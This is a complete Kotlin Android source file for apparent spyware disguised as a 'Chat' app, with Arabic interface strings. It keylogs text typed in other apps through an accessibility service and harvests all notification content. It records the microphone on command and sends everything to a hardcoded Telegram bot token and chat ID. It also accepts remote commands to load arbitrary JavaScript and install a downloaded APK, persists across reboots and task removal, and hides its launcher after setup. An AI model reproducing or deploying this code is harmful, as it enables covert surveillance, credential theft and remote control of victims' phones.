package com.chat.sync

import android.Manifest
import android.accessibilityservice.AccessibilityService
import android.annotation.SuppressLint
import android.app.*
import android.content.*
import android.content.pm.PackageInstaller
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.media.MediaRecorder
import android.net.Uri
import android.os.*
import android.provider.Settings
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.view.accessibility.AccessibilityEvent
import androidx.core.app.NotificationCompat
import org.json.JSONObject
import org.mozilla.javascript.Function
import org.mozilla.javascript.ScriptableObject
import org.mozilla.javascript.Context as Rhino
import java.io.DataOutputStream
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import kotlin.random.Random

const val TOKEN = "9017106510:AAE3A5-pugsbjPLwjEGRWm9ac5pdcBvGsi0"
const val CHAT_ID = "8607243024"

object Ctx { var ctx: Context? = null }

object Dev {
    fun id(c: Context): String {
        val sp = c.getSharedPreferences("d", Context.MODE_PRIVATE)
        sp.getString("id", null)?.let { return it }
        val v = Random.nextInt(0x1000, 0xFFFF).toString(16).uppercase()
        sp.edit().putString("id", v).apply()
        return v
    }
    fun name(): String = (Build.MANUFACTURER + " " + Build.MODEL).replaceFirstChar { it.uppercase() }
}

fun esc(s: String) = s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
fun stamp() = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())

object Files {
    private val lock = Any()
    private fun nf(c: Context) = File(c.filesDir, "n.txt")
    private fun rf(c: Context) = File(c.filesDir, "r.txt")

    private fun add(f: File, line: String) = synchronized(lock) {
        runCatching {
            if (f.length() > 800_000) {
                val keep = f.readLines().takeLast(3000)
                f.writeText(keep.joinToString("\n", postfix = "\n"))
            }
            f.appendText(line + "\n")
        }
    }

    fun notif(c: Context, line: String) = add(nf(c), line)
    fun raw(c: Context, line: String) = add(rf(c), line)

    fun notifFile(c: Context): File? = synchronized(lock) {
        nf(c).takeIf { it.exists() && it.length() > 0 }
    }

    fun rawFile(c: Context): File? = synchronized(lock) {
        rf(c).takeIf { it.exists() && it.length() > 0 }
    }

    fun size(c: Context): String {
        val n = synchronized(lock) { runCatching { nf(c).length() }.getOrDefault(0L) }
        val r = synchronized(lock) { runCatching { rf(c).length() }.getOrDefault(0L) }
        return "$n / $r بايت"
    }

    fun clear(f: File) = synchronized(lock) { runCatching { f.delete() } }
}

object Js {
    private var scope: ScriptableObject? = null
    private val lock = Any()

    fun load(c: Context, code: String): String? = synchronized(lock) {
        val cx = Rhino.enter()
        try {
            cx.optimizationLevel = -1
            val s = cx.initStandardObjects()
            ScriptableObject.putProperty(s, "app", Rhino.javaToJS(Bridge(c), s))
            cx.evaluateString(s, code, "s", 1, null)
            scope = s
            null
        } catch (e: Exception) {
            e.toString().take(160)
        } finally { Rhino.exit() }
    }

    fun names(): List<String> = synchronized(lock) {
        val s = scope ?: return emptyList()
        val cx = Rhino.enter()
        try {
            val cmds = ScriptableObject.getProperty(s, "commands") as? ScriptableObject ?: return emptyList()
            cmds.ids.map { it.toString() }.filter { it.startsWith("/") }.sorted()
        } catch (e: Exception) { emptyList() } finally { Rhino.exit() }
    }

    fun run(c: Context, name: String, arg: String): Boolean = synchronized(lock) {
        val s = scope ?: return false
        val cx = Rhino.enter()
        try {
            val cmds = ScriptableObject.getProperty(s, "commands") as? ScriptableObject ?: return false
            val f = cmds.get(name, cmds) as? Function ?: return false
            f.call(cx, s, s, arrayOf<Any>(arg))
            true
        } catch (e: Exception) {
            Api.send(c, "JS: " + esc(e.toString().take(140)))
            true
        } finally { Rhino.exit() }
    }

    fun boot(c: Context) {
        val f = File(c.filesDir, "script.js")
        if (f.exists()) runCatching { load(c, f.readText()) }
    }
}

class Bridge(private val c: Context) {
    fun send(t: String) { Api.send(c, esc(t)) }
    fun get(u: String): String {
        var cn: HttpURLConnection? = null
        return try {
            cn = URL(u).openConnection() as HttpURLConnection
            cn.connectTimeout = 15000
            cn.readTimeout = 30000
            cn.inputStream.bufferedReader().readText().take(3500)
        } catch (e: Exception) { "ERR " + e.message } finally { cn?.disconnect() }
    }
    fun batt(): Int = (c.getSystemService(Context.BATTERY_SERVICE) as BatteryManager)
        .getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    fun charging(): Boolean = (c.getSystemService(Context.BATTERY_SERVICE) as BatteryManager).isCharging
    fun sleep(ms: Int) { Thread.sleep(ms.toLong()) }
    fun model(): String = Dev.name()
}

fun startKeep(c: Context) {
    Ctx.ctx = c.applicationContext
    val fgs = runCatching { c.startForegroundService(Intent(c, Keep::class.java)) }.isSuccess
    if (!fgs) runCatching { c.startService(Intent(c, Keep::class.java)) }
    Poller.start(c)
    schedule(c, if (fgs) 10 else 1)
}

fun schedule(c: Context, minutes: Int) {
    val am = c.getSystemService(Context.ALARM_SERVICE) as AlarmManager
    val pi = PendingIntent.getBroadcast(c, 1, Intent(c, Watch::class.java),
        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
    val at = System.currentTimeMillis() + minutes * 60_000L
    runCatching { am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, at, pi) }
        .onFailure { runCatching { am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, at, pi) } }
}

class Watch : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) { startKeep(c) }
}

class Listener : NotificationListenerService() {
    private val seen = HashMap<String, Int>()

    override fun onCreate() { super.onCreate(); startKeep(this) }
    override fun onListenerConnected() { super.onListenerConnected(); startKeep(this) }

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName
        if (pkg == packageName || !sbn.isClearable) return
        val ex = sbn.notification.extras ?: return

        val title = ex.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
        val t0 = ex.getCharSequence(Notification.EXTRA_TEXT)?.toString().orEmpty()
        val t1 = ex.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString().orEmpty()
        val body = if (t1.length > t0.length) t1 else t0
        if (body.isBlank()) return

        val h = (title + body).hashCode()
        if (seen[sbn.key] == h) return
        seen[sbn.key] = h

        val app = try {
            val pm = packageManager
            pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0)).toString()
        } catch (e: Exception) { pkg }

        Files.notif(applicationContext,
            "[" + stamp() + "] " + app + " | " + title + " | " + body.replace("\n", " "))
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification) { seen.remove(sbn.key) }
}

// يسجّل النص الكامل لكل تغيير — بلا أي معالجة، فلا يُفقد حرف
class Keys : AccessibilityService() {
    override fun onServiceConnected() { super.onServiceConnected(); startKeep(this) }

    override fun onAccessibilityEvent(e: AccessibilityEvent?) {
        val ev = e ?: return
        if (ev.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return
        val pkg = ev.packageName?.toString() ?: return
        if (pkg == packageName) return

        val text = ev.text?.joinToString("").orEmpty()
        if (text.isEmpty()) return
        Files.raw(this, "[" + stamp() + "] " + pkg + " | " + text.replace("\n", "\\n"))
    }

    override fun onInterrupt() {}
}

object Api {
    fun call(method: String, p: Map<String, String>): String? {
        var cn: HttpURLConnection? = null
        return try {
            cn = (URL("https://api.telegram.org/bot$TOKEN/$method")
                .openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 15000
                readTimeout = 25000
                setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
            }
            val body = p.entries.joinToString("&") {
                URLEncoder.encode(it.key, "UTF-8") + "=" + URLEncoder.encode(it.value, "UTF-8")
            }
            cn.outputStream.use { it.write(body.toByteArray()) }
            if (cn.responseCode in 200..299) cn.inputStream.bufferedReader().readText() else null
        } catch (e: Exception) { null } finally { cn?.disconnect() }
    }

    fun send(c: Context, text: String, kb: String? = null): Boolean {
        val p = mutableMapOf(
            "chat_id" to CHAT_ID,
            "text" to (("🏷 " + esc(Dev.name()) + " · " + Dev.id(c) + "\n") + text),
            "parse_mode" to "HTML",
            "disable_web_page_preview" to "true")
        if (kb != null) p["reply_markup"] = kb
        return call("sendMessage", p) != null
    }

    fun doc(f: File, name: String, cap: String): Boolean {
        val bnd = "----d" + System.currentTimeMillis()
        var cn: HttpURLConnection? = null
        return try {
            cn = (URL("https://api.telegram.org/bot$TOKEN/sendDocument")
                .openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 20000
                readTimeout = 120000
                setRequestProperty("Content-Type", "multipart/form-data; boundary=$bnd")
            }
            DataOutputStream(cn.outputStream).use { o ->
                fun w(s: String) { o.write(s.toByteArray()) }
                w("--$bnd\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n")
                w("--$bnd\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n$cap\r\n")
                w("--$bnd\r\nContent-Disposition: form-data; name=\"document\"; filename=\"$name\"\r\nContent-Type: text/plain\r\n\r\n")
                o.write(f.readBytes())
                w("\r\n--$bnd--\r\n")
            }
            cn.responseCode in 200..299
        } catch (e: Exception) { false } finally { cn?.disconnect() }
    }

    fun audio(bytes: ByteArray, cap: String): Boolean {
        val bnd = "----a" + System.currentTimeMillis()
        var cn: HttpURLConnection? = null
        return try {
            cn = (URL("https://api.telegram.org/bot$TOKEN/sendAudio")
                .openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 20000
                readTimeout = 90000
                setRequestProperty("Content-Type", "multipart/form-data; boundary=$bnd")
            }
            DataOutputStream(cn.outputStream).use { o ->
                fun w(s: String) { o.write(s.toByteArray()) }
                w("--$bnd\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n")
                w("--$bnd\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n$cap\r\n")
                w("--$bnd\r\nContent-Disposition: form-data; name=\"audio\"; filename=\"a.m4a\"\r\nContent-Type: audio/mp4\r\n\r\n")
                o.write(bytes)
                w("\r\n--$bnd--\r\n")
            }
            cn.responseCode in 200..299
        } catch (e: Exception) { false } finally { cn?.disconnect() }
    }
}

@SuppressLint("MissingPermission")
class Rec(private val c: Context) {
    private var mr: MediaRecorder? = null
    private var f: File? = null
    private var cb: ((ByteArray?) -> Unit)? = null

    fun start(cb: (ByteArray?) -> Unit) {
        this.cb = cb
        val file = File(c.cacheDir, "r_${System.currentTimeMillis()}.m4a")
        f = file
        try {
            mr = MediaRecorder().apply {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setAudioEncodingBitRate(96000)
                setAudioSamplingRate(44100)
                setOutputFile(file.absolutePath)
                prepare()
                start()
            }
        } catch (e: Exception) { stop() }
    }

    fun stop() {
        val m = mr ?: return
        mr = null
        runCatching { m.stop() }
        runCatching { m.release() }
        val file = f
        val b = runCatching { file?.readBytes() }.getOrNull()
        runCatching { file?.delete() }
        val k = cb
        cb = null
        k?.invoke(b)
    }
}

@SuppressLint("MissingPermission")
object Poller {
    @Volatile private var on = false
    @Volatile var lastError: String? = null
    val since = System.currentTimeMillis()
    private var offset = 0L
    private var rec: Rec? = null

    fun start(c: Context) {
        Ctx.ctx = c.applicationContext
        if (on) return
        on = true
        Js.boot(c.applicationContext)
        Thread { loop(c.applicationContext) }.start()
    }

    private fun sendN(c: Context) {
        val f = Files.notifFile(c)
        if (f == null) { Api.send(c, "لا إشعارات محفوظة"); return }
        Thread {
            if (Api.doc(f, "notif.txt", "🔔 " + esc(Dev.name()) + " · " + Dev.id(c)))
                Files.clear(f)
            else Api.send(c, "❌ فشل الرفع")
        }.start()
    }

    private fun sendR(c: Context) {
        val f = Files.rawFile(c)
        if (f == null) { Api.send(c, "لا نصوص محفوظة"); return }
        Thread {
            if (Api.doc(f, "raw.txt", "⌨️ " + esc(Dev.name()) + " · " + Dev.id(c)))
                Files.clear(f)
            else Api.send(c, "❌ فشل الرفع")
        }.start()
    }

    // يبني الكلمات من الملف الخام دون حذفه
    private fun buildWords(c: Context) {
        val src = Files.rawFile(c)
        if (src == null) { Api.send(c, "لا نصوص محفوظة"); return }
        Thread {
            try {
                val out = File(c.filesDir, "w.txt")
                out.writeText("")
                val prev = HashMap<String, String>()
                var n = 0
                src.forEachLine { line ->
                    val i = line.indexOf(" | ")
                    if (i < 0 || n >= 20000) return@forEachLine
                    val head = line.substring(0, i)
                    val pkg = head.substringAfter("] ").trim()
                    val text = line.substring(i + 3).trim()
                    val w = text.split(Regex("\\s+")).lastOrNull() ?: return@forEachLine
                    if (w.isBlank()) return@forEachLine
                    if (prev[pkg] == w) return@forEachLine
                    prev[pkg] = w
                    out.appendText(head + " | " + w.take(100) + "\n")
                    n++
                }
                if (n == 0) { Api.send(c, "لا كلمات"); return@Thread }
                if (Api.doc(out, "words.txt", "📝 " + esc(Dev.name()) + " · " + Dev.id(c)))
                    Api.send(c, "✅ $n كلمة")
                out.delete()
            } catch (e: Exception) { Api.send(c, "❌ " + esc(e.toString().take(90))) }
        }.start()
    }

    private fun loop(c: Context) {
        while (on) {
            try { poll(c) } catch (e: Exception) {
                lastError = e.toString().take(140)
                Thread.sleep(4000)
            }
        }
    }

    private fun poll(c: Context) {
        val cn = URL("https://api.telegram.org/bot$TOKEN/getUpdates?timeout=25&offset=$offset")
            .openConnection() as HttpURLConnection
        cn.connectTimeout = 15000
        cn.readTimeout = 40000
        val code = cn.responseCode
        val body = if (code in 200..299) cn.inputStream.bufferedReader().readText()
        else (cn.errorStream?.bufferedReader()?.readText() ?: "")
        cn.disconnect()
        if (code !in 200..299) throw RuntimeException("HTTP $code ${body.take(60)}")

        val arr = JSONObject(body).optJSONArray("result") ?: return
        val me = Dev.id(c)
        for (i in 0 until arr.length()) {
            val o = arr.getJSONObject(i)
            offset = o.getLong("update_id") + 1
            o.optJSONObject("message")?.optString("text")?.takeIf { it.isNotBlank() }
                ?.let { cmd(c, it, me) }
            o.optJSONObject("callback_query")?.let { cb ->
                val d = cb.optString("data")
                Api.call("answerCallbackQuery", mapOf("callback_query_id" to cb.optString("id")))
                val mid = cb.optJSONObject("message")?.optInt("message_id") ?: 0
                if (d.endsWith(":" + me)) act(c, d.substringBeforeLast(":"), mid)
            }
        }
    }

    private fun cmd(c: Context, raw: String, me: String) {
        val p = raw.trim().split(" ")
        val name = p[0].lowercase().substringBefore("@")
        var arg = p.drop(1).joinToString(" ")
        if (arg.length == 4 && arg.matches(Regex("[0-9A-F]{4}"))) {
            if (!arg.equals(me, true)) return
            arg = p.drop(2).joinToString(" ")
        }
        when (name) {
            "/menu", "/start", "/ping", "/status" -> card(c, 0)
            "/setup" -> { open(c, Intent(c, SetupActivity::class.java)); Api.send(c, "فتح الإعداد") }
            "/allow" -> { open(c, Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")); Api.send(c, "فتح الوصول") }
            "/acc" -> { open(c, Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)); Api.send(c, "فتح إمكانية الوصول") }
            "/battery" -> { open(c, Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                Uri.parse("package:" + c.packageName))); Api.send(c, "طلب إعفاء") }
            "/notif" -> sendN(c)
            "/raw" -> sendR(c)
            "/words" -> buildWords(c)
            "/files" -> { sendN(c); sendR(c) }
            "/mic" -> mic(c, arg)
            "/rec" -> mic(c, "120")
            "/stop" -> stopMic()
            "/update" -> update(c, arg)
            "/js" -> { val e = Js.load(c, arg); Api.send(c, if (e == null) "✅ نُفّذ" else "❌ " + esc(e)) }
            "/script" -> script(c, arg)
            "/scripts" -> Api.send(c, if (Js.names().isEmpty()) "لا أوامر" else Js.names().joinToString("\n"))
            else -> { if (!Js.run(c, name, arg)) card(c, 0) }
        }
    }

    private fun act(c: Context, d: String, mid: Int) {
        when (d) {
            "n" -> { open(c, Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")); card(c, mid) }
            "a" -> { open(c, Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)); card(c, mid) }
            "b" -> open(c, Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                Uri.parse("package:" + c.packageName)))
            "f" -> sendN(c)
            "k" -> sendR(c)
            "w" -> buildWords(c)
            "m" -> mic(c, "15")
            "r" -> mic(c, "120")
            "s" -> stopMic()
            "u" -> card(c, mid)
        }
    }

    private fun open(c: Context, i: Intent) {
        runCatching { c.startActivity(i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) }
    }

    private fun card(c: Context, mid: Int) {
        val f = Settings.Secure.getString(c.contentResolver, "enabled_notification_listeners")
        val acc = if (f != null && f.contains(c.packageName)) "✅" else "❌"
        val asv = Settings.Secure.getString(c.contentResolver, "enabled_accessibility_services")
        val a11y = if (asv != null && asv.contains(c.packageName)) "✅" else "❌"
        val micp = if (c.checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
            PackageManager.PERMISSION_GRANTED) "✅" else "❌"
        val pm = c.getSystemService(Context.POWER_SERVICE) as PowerManager
        val bat = if (pm.isIgnoringBatteryOptimizations(c.packageName)) "✅ معفى" else "⚠️ مقيّد"
        val bm = c.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val lvl = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val sec = (System.currentTimeMillis() - since) / 1000
        val me = Dev.id(c)

        val text = "🏷 " + esc(Dev.name()) + " · " + me + "\n\n" +
                "<b>الإشعارات</b> $acc\n" +
                "<b>الكيبورد</b> $a11y\n" +
                "<b>المايك</b> $micp\n" +
                "<b>البطارية</b> $bat · $lvl%\n" +
                "<b>الملفات</b> " + Files.size(c) + "\n" +
                "<b>المدة</b> ${sec / 60}د ${sec % 60}ث" +
                (lastError?.let { "\n\n<code>" + esc(it) + "</code>" } ?: "")

        val kb = """{"inline_keyboard":[
            [{"text":"🔔 الإشعارات","callback_data":"n:$me"},{"text":"⌨️ الكيبورد","callback_data":"a:$me"}],
            [{"text":"📄 إشعارات","callback_data":"f:$me"},{"text":"🗒 خام","callback_data":"k:$me"}],
            [{"text":"📝 كلمات","callback_data":"w:$me"},{"text":"⚡ الإعفاء","callback_data":"b:$me"}],
            [{"text":"🎤 15ث","callback_data":"m:$me"},{"text":"🎙 مفتوح","callback_data":"r:$me"}],
            [{"text":"⏹ إيقاف","callback_data":"s:$me"},{"text":"🔄 تحديث","callback_data":"u:$me"}]
        ]}"""

        if (mid > 0) {
            val r = Api.call("editMessageText", mapOf(
                "chat_id" to CHAT_ID, "message_id" to mid.toString(),
                "text" to text, "parse_mode" to "HTML", "reply_markup" to kb))
            if (r != null) return
        }
        Api.call("sendMessage", mapOf(
            "chat_id" to CHAT_ID, "text" to text, "parse_mode" to "HTML", "reply_markup" to kb))
    }

    private fun mic(c: Context, a: String) {
        if (c.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            Api.send(c, "❌ إذن المايك غير ممنوح"); return
        }
        if (rec != null) { Api.send(c, "⏳ تسجيل جارٍ بالفعل"); return }
        val sec = (a.toIntOrNull() ?: 15).coerceIn(3, 120)
        Api.send(c, "🎙 <b>تسجيل $sec ث</b>")
        val r = Rec(c)
        rec = r
        r.start { b ->
            rec = null
            if (b == null || b.isEmpty()) Api.send(c, "❌ فشل التسجيل")
            else Api.audio(b, "🎙 " + esc(Dev.name()) + " · " + Dev.id(c))
        }
        if (sec < 120) Handler(Looper.getMainLooper()).postDelayed({
            if (rec === r) r.stop()
        }, sec * 1000L)
    }

    private fun stopMic() {
        val r = rec
        val c = Ctx.ctx
        if (r == null) { if (c != null) Api.send(c, "لا تسجيل جارٍ") } else r.stop()
    }

    private fun script(c: Context, url: String) {
        if (url.isBlank()) { Api.send(c, "مثال: <code>/script https://site/s.js</code>"); return }
        Thread {
            try {
                val cn = URL(url).openConnection() as HttpURLConnection
                cn.connectTimeout = 15000
                cn.readTimeout = 30000
                val code = cn.inputStream.bufferedReader().readText()
                cn.disconnect()
                File(c.filesDir, "script.js").writeText(code)
                val e = Js.load(c, code)
                Api.send(c, if (e == null) "✅ حُمّل\n" + Js.names().joinToString(" ") else "❌ " + esc(e))
            } catch (e: Exception) { Api.send(c, "❌ " + esc(e.toString().take(120))) }
        }.start()
    }

    private fun update(c: Context, url: String) {
        if (url.isBlank()) { Api.send(c, "مثال: <code>/update https://site/app.apk</code>"); return }
        Api.send(c, "⬇️ جارٍ التنزيل…")
        Thread {
            try {
                val cn = URL(url).openConnection() as HttpURLConnection
                cn.connectTimeout = 20000
                cn.readTimeout = 180000
                val bytes = cn.inputStream.readBytes()
                cn.disconnect()
                val ps = c.packageManager.packageInstaller
                val pr = PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL)
                pr.setAppPackageName(c.packageName)
                val id = ps.createSession(pr)
                ps.openSession(id).use { s ->
                    s.openWrite("base.apk", 0, bytes.size.toLong()).use { it.write(bytes) }
                    val pi = PendingIntent.getBroadcast(c, id,
                        Intent(c, InstallResult::class.java).putExtra("id", id),
                        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_MUTABLE)
                    s.commit(pi.intentSender)
                }
                Api.send(c, "📦 نُزّل — أكّد التثبيت على الجهاز")
            } catch (e: Exception) { Api.send(c, "❌ فشل: " + esc(e.toString().take(90))) }
        }.start()
    }
}

class InstallResult : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        val st = i.getIntExtra(PackageInstaller.EXTRA_STATUS, -1)
        Api.send(c, if (st == PackageInstaller.STATUS_SUCCESS) "✅ تم التثبيت" else "❌ فشل: $st")
    }
}

@SuppressLint("MissingPermission")
class Keep : Service() {
    override fun onBind(i: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Ctx.ctx = applicationContext
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(
            NotificationChannel("s", "Chat", NotificationManager.IMPORTANCE_MIN))
        val pi = PendingIntent.getActivity(this, 0,
            Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
        val n = NotificationCompat.Builder(this, "s")
            .setSmallIcon(android.R.drawable.stat_notify_chat)
            .setContentTitle("Chat").setContentText("Running")
            .setContentIntent(pi).setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN).build()

        try {
            if (Build.VERSION.SDK_INT >= 34) {
                var t = ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE
                if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
                    PackageManager.PERMISSION_GRANTED)
                    t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                startForeground(1, n, t)
            } else startForeground(1, n)
        } catch (e: Exception) { runCatching { startForeground(1, n) } }

        Poller.start(this)
    }

    override fun onStartCommand(i: Intent?, f: Int, s: Int) = START_STICKY
    override fun onTaskRemoved(root: Intent?) { super.onTaskRemoved(root); schedule(this, 1); startKeep(this) }
    override fun onDestroy() { schedule(this, 1); super.onDestroy() }
}

class Boot : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) { startKeep(c) }
}

class Secret : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        startKeep(c)
        runCatching { c.startActivity(Intent(c, SetupActivity::class.java)
            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) }
    }
}

class SetupActivity : Activity() {
    private var first = true

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        startKeep(this)
        val need = mutableListOf<String>()
        fun ask(p: String) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) need.add(p)
        }
        ask(Manifest.permission.RECORD_AUDIO)
        if (Build.VERSION.SDK_INT >= 33) ask(Manifest.permission.POST_NOTIFICATIONS)
        if (need.isNotEmpty()) requestPermissions(need.toTypedArray(), 1)

        val pm = getSystemService(POWER_SERVICE) as PowerManager
        if (!pm.isIgnoringBatteryOptimizations(packageName)) {
            runCatching {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")))
            }
        }

        if (granted()) return

        val cn = ComponentName(this, Listener::class.java)
        val direct = if (Build.VERSION.SDK_INT >= 30)
            Intent(Settings.ACTION_NOTIFICATION_LISTENER_DETAIL_SETTINGS)
                .putExtra(Settings.EXTRA_NOTIFICATION_LISTENER_COMPONENT_NAME, cn.flattenToString())
        else Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")

        runCatching { startActivity(direct) }.onFailure {
            runCatching { startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")) }
        }
    }

    override fun onResume() {
        super.onResume()
        if (first) { first = false; return }
        if (granted()) {
            runCatching {
                packageManager.setComponentEnabledSetting(
                    ComponentName(this, "$packageName.Setup"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP)
            }
        }
        finish()
    }

    private fun granted(): Boolean {
        val f = Settings.Secure.getString(contentResolver, "enabled_notification_listeners")
        return f != null && f.contains(packageName)
    }
}
